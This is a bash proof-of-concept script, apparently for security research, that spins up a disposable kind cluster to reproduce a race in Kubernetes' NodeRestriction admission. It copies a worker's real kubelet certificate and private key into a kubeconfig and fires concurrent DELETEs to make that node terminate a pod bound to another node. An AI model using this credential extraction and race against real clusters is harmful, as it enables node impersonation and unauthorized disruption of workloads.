#!/usr/bin/env bash
set -Eeuo pipefail

: "${K8S_VERSION:?K8S_VERSION must be set}"
: "${NODE_IMAGE:?NODE_IMAGE must be set}"

CLUSTER_NAME="node-delete-stale-pod"
NAMESPACE="node-delete-race-poc"
WORK_DIR="${RUNNER_TEMP:-/tmp}/node-delete-race"
mkdir -p "$WORK_DIR"
ADMIN_KUBECONFIG="$WORK_DIR/admin.kubeconfig"
NODE_CLIENT_PEM="$WORK_DIR/node-client.pem"
NODE_CERT="$WORK_DIR/node-client.crt"
NODE_KEY="$WORK_DIR/node-client.key"
NODE_KUBECONFIG="$WORK_DIR/node.kubeconfig"
CA_FILE="$WORK_DIR/ca.crt"
ADMIN_CERT="$WORK_DIR/admin-client.crt"
ADMIN_KEY="$WORK_DIR/admin-client.key"
RESULTS_FILE="$WORK_DIR/delete-results.csv"
NEW_POD_UID_FILE="$WORK_DIR/new-pod-uid"
RACE_LOG="$WORK_DIR/race.log"

cleanup() {
  if [[ "${KEEP_CLUSTER:-0}" != "1" ]]; then
    kind delete cluster --name "$CLUSTER_NAME" >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT

cat > "$WORK_DIR/kind.yaml" <<EOF
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
- role: control-plane
- role: worker
- role: worker
EOF

echo "[INFO] Create Kubernetes $K8S_VERSION cluster"
kind create cluster --name "$CLUSTER_NAME" --image "$NODE_IMAGE" --config "$WORK_DIR/kind.yaml" --wait 180s
kind export kubeconfig --name "$CLUSTER_NAME" --kubeconfig "$ADMIN_KUBECONFIG"
export KUBECONFIG="$ADMIN_KUBECONFIG"

kubectl version --output=yaml
kubectl wait --for=condition=Ready node --all --timeout=180s

mapfile -t WORKERS < <(kubectl get nodes -o json | jq -r '.items[].metadata.name | select(contains("worker"))' | sort)
if [[ "${#WORKERS[@]}" -ne 2 ]]; then
  echo "[FAIL] Expected two worker nodes"
  kubectl get nodes -o wide
  exit 1
fi
NODE_A="${WORKERS[0]}"
NODE_B="${WORKERS[1]}"
echo "[INFO] Node A (attacker kubelet): $NODE_A"
echo "[INFO] Node B (replacement Pod): $NODE_B"

# Extract the real kubelet client certificate from Node A. A kubelet is allowed
# to DELETE Pods by the Node authorizer; NodeRestriction must ensure that the
# Pod is still bound to that same Node when the deletion is committed.
echo "[INFO] Discover kubelet credential files inside $NODE_A"
docker exec "$NODE_A" sh -c 'for d in /var/lib/kubelet/pki /etc/kubernetes/pki /etc/kubernetes; do echo "--- $d"; ls -la "$d" 2>/dev/null || true; done; find /var/lib/kubelet /etc/kubernetes -maxdepth 5 -type f 2>/dev/null | sort | head -n 80'
NODE_CERT_REAL="$(docker exec "$NODE_A" readlink -f /var/lib/kubelet/pki/kubelet-client-current.pem)"
echo "[INFO] Resolved kubelet client cert path: $NODE_CERT_REAL"
docker cp "$NODE_A:$NODE_CERT_REAL" "$NODE_CLIENT_PEM"
if [[ ! -s "$NODE_CLIENT_PEM" ]]; then
  echo "[FAIL] Resolved kubelet client certificate file is empty"
  exit 1
fi
awk '/-----BEGIN CERTIFICATE-----/{copy=1} copy{print} /-----END CERTIFICATE-----/{exit}' "$NODE_CLIENT_PEM" > "$NODE_CERT"
awk '/-----BEGIN .*PRIVATE KEY-----/{copy=1} copy{print} /-----END .*PRIVATE KEY-----/{if(copy) exit}' "$NODE_CLIENT_PEM" > "$NODE_KEY"
if ! grep -q "BEGIN CERTIFICATE" "$NODE_CERT" || ! grep -q "PRIVATE KEY" "$NODE_KEY"; then
  echo "[FAIL] Could not extract kubelet client certificate and private key"
  openssl x509 -in "$NODE_CLIENT_PEM" -noout -subject || true
  exit 1
fi
SUBJECT="$(openssl x509 -in "$NODE_CERT" -noout -subject)"
echo "[INFO] Kubelet certificate subject: $SUBJECT"
if ! grep -Fq "system:node:$NODE_A" <<<"$SUBJECT"; then
  echo "[FAIL] Extracted certificate does not belong to Node A"
  exit 1
fi

SERVER="$(kubectl config view --minify -o jsonpath='{.clusters[0].cluster.server}')"
CA_DATA="$(kubectl config view --raw --minify -o jsonpath='{.clusters[0].cluster.certificate-authority-data}')"
printf '%s' "$CA_DATA" | base64 -d > "$CA_FILE"
ADMIN_CERT_DATA="$(kubectl config view --raw --minify -o jsonpath='{.users[0].user.client-certificate-data}')"
ADMIN_KEY_DATA="$(kubectl config view --raw --minify -o jsonpath='{.users[0].user.client-key-data}')"
printf '%s' "$ADMIN_CERT_DATA" | base64 -d > "$ADMIN_CERT"
printf '%s' "$ADMIN_KEY_DATA" | base64 -d > "$ADMIN_KEY"
chmod 600 "$ADMIN_CERT" "$ADMIN_KEY"
cat > "$NODE_KUBECONFIG" <<EOF
apiVersion: v1
kind: Config
clusters:
- name: kind
  cluster:
    server: $SERVER
    certificate-authority-data: $CA_DATA
users:
- name: node-a
  user:
    client-certificate-data: $(base64 -w0 "$NODE_CERT")
    client-key-data: $(base64 -w0 "$NODE_KEY")
contexts:
- name: node-a
  context:
    cluster: kind
    user: node-a
current-context: node-a
EOF
chmod 600 "$NODE_KUBECONFIG"

kubectl create namespace "$NAMESPACE"
# Slow the disposable control plane slightly to widen the informer/storage
# scheduling window without changing the NodeRestriction implementation.
docker update --cpus=0.75 "$CLUSTER_NAME-control-plane" >/dev/null
(
  cd "$WORK_DIR"
  GO111MODULE=off go build -o race-delete "$GITHUB_WORKSPACE/security-research/k8s-noderestriction-stale-pod-delete/poc/race-delete.go"
)

# A pod on Node A is intentionally created first so Node A can legitimately
# delete it and knows its stable namespace/name.
run_attempt() {
  local index="$1"
  local pod_name="same-name-$index"
  local old_yaml="$WORK_DIR/old-$index.yaml"
  local new_yaml="$WORK_DIR/new-$index.yaml"
  local new_json="$WORK_DIR/new-$index.json"
  local old_json="$WORK_DIR/old-$index.json"
  local old_uid new_uid
  rm -f "$NEW_POD_UID_FILE" "$RESULTS_FILE" "$RACE_LOG"

  cat > "$old_yaml" <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: $pod_name
  namespace: $NAMESPACE
spec:
  nodeName: $NODE_A
  restartPolicy: Always
  terminationGracePeriodSeconds: 30
  containers:
  - name: sleeper
    image: registry.k8s.io/pause:3.10
    imagePullPolicy: IfNotPresent
EOF
  cat > "$new_yaml" <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: $pod_name
  namespace: $NAMESPACE
spec:
  nodeName: $NODE_B
  restartPolicy: Always
  terminationGracePeriodSeconds: 30
  containers:
  - name: sleeper
    image: registry.k8s.io/pause:3.10
    imagePullPolicy: IfNotPresent
EOF

  kubectl create -f "$old_yaml" -o json > "$old_json"
  old_uid="$(jq -er '.metadata.uid' "$old_json")"
  kubectl -n "$NAMESPACE" wait --for=condition=Ready "pod/$pod_name" --timeout=120s

  # Control: Node A can GET the old Pod because it is genuinely assigned to A.
  kubectl --kubeconfig="$NODE_KUBECONFIG" -n "$NAMESPACE" get pod "$pod_name" -o json >/dev/null

  # Prepare a valid replacement Pod object locally. The Go race driver
  # creates it over the admin TLS connection immediately after it observes
  # the old UID's successful DELETE response.
  kubectl create --dry-run=client -f "$new_yaml" -o json > "$new_json"

  echo "[INFO] Attempt $index: old Pod $pod_name UID=$old_uid on $NODE_A"
  echo "[INFO] Start concurrent DELETEs using Node A's real kubelet certificate"
  RESULTS_FILE="$RESULTS_FILE" NEW_POD_UID_FILE="$NEW_POD_UID_FILE" \
    "$WORK_DIR/race-delete" "$SERVER" "$CA_FILE" "$NODE_CERT" "$NODE_KEY" \
    "$ADMIN_CERT" "$ADMIN_KEY" "$NAMESPACE" "$pod_name" "$old_uid" 10 128 "$new_json" > "$RACE_LOG" 2>&1 &
  local race_pid=$!

  local race_rc=0
  wait "$race_pid" || race_rc=$?
  cat "$RACE_LOG"
  if [[ ! -s "$NEW_POD_UID_FILE" ]]; then
    echo "[INFO] The race driver did not create the replacement Pod"
    return 1
  fi
  new_uid="$(cat "$NEW_POD_UID_FILE")"
  echo "[INFO] Replacement Pod $pod_name UID=$new_uid on $NODE_B"

  if [[ -f "$RESULTS_FILE" ]] && awk -F, -v uid="$new_uid" '$3 == uid && $4 != "" {found=1} END{exit !found}' "$RESULTS_FILE"; then
    echo "[PROOF] Node A forced replacement Pod UID=$new_uid on Node B=$NODE_B into Terminating"
    return 0
  fi
  if [[ -f "$RESULTS_FILE" ]] && awk -F, -v uid="$new_uid" '$3 == uid && $4 != "" {found=1} END{exit !found}' "$RESULTS_FILE"; then
    echo "[PROOF] Node A forced replacement Pod UID=$new_uid on Node B=$NODE_B into Terminating"
    return 0
  fi

  # Give informers time to converge, then verify the non-racy control is denied.
  sleep 1
  if kubectl --kubeconfig="$NODE_KUBECONFIG" -n "$NAMESPACE" delete pod "$pod_name" --grace-period=30 --wait=false >"$WORK_DIR/negative.out" 2>&1; then
    echo "[WARN] Node A DELETE still succeeded after cache convergence; inspect response"
    cat "$WORK_DIR/negative.out"
    kubectl -n "$NAMESPACE" delete pod "$pod_name" --grace-period=0 --wait=true >/dev/null 2>&1 || true
    return 1
  fi
  if ! grep -Eqi 'forbidden|403|can only delete pods' "$WORK_DIR/negative.out"; then
    echo "[WARN] Negative control failed for an unexpected reason"
    cat "$WORK_DIR/negative.out"
  else
    echo "[PASS] After cache convergence, Node A cannot delete the replacement Pod on Node B"
  fi
  kubectl -n "$NAMESPACE" delete pod "$pod_name" --grace-period=0 --wait=true >/dev/null 2>&1 || true
  return 1
}

for attempt in $(seq 1 12); do
  if run_attempt "$attempt"; then
    echo "[RESULT] Stale NodeRestriction Pod lister authorized cross-node deletion on Kubernetes $K8S_VERSION"
    exit 0
  fi
done

echo "[NO-REPRO] No stale-cache window was hit in 12 concurrent attempts on Kubernetes $K8S_VERSION"
exit 1
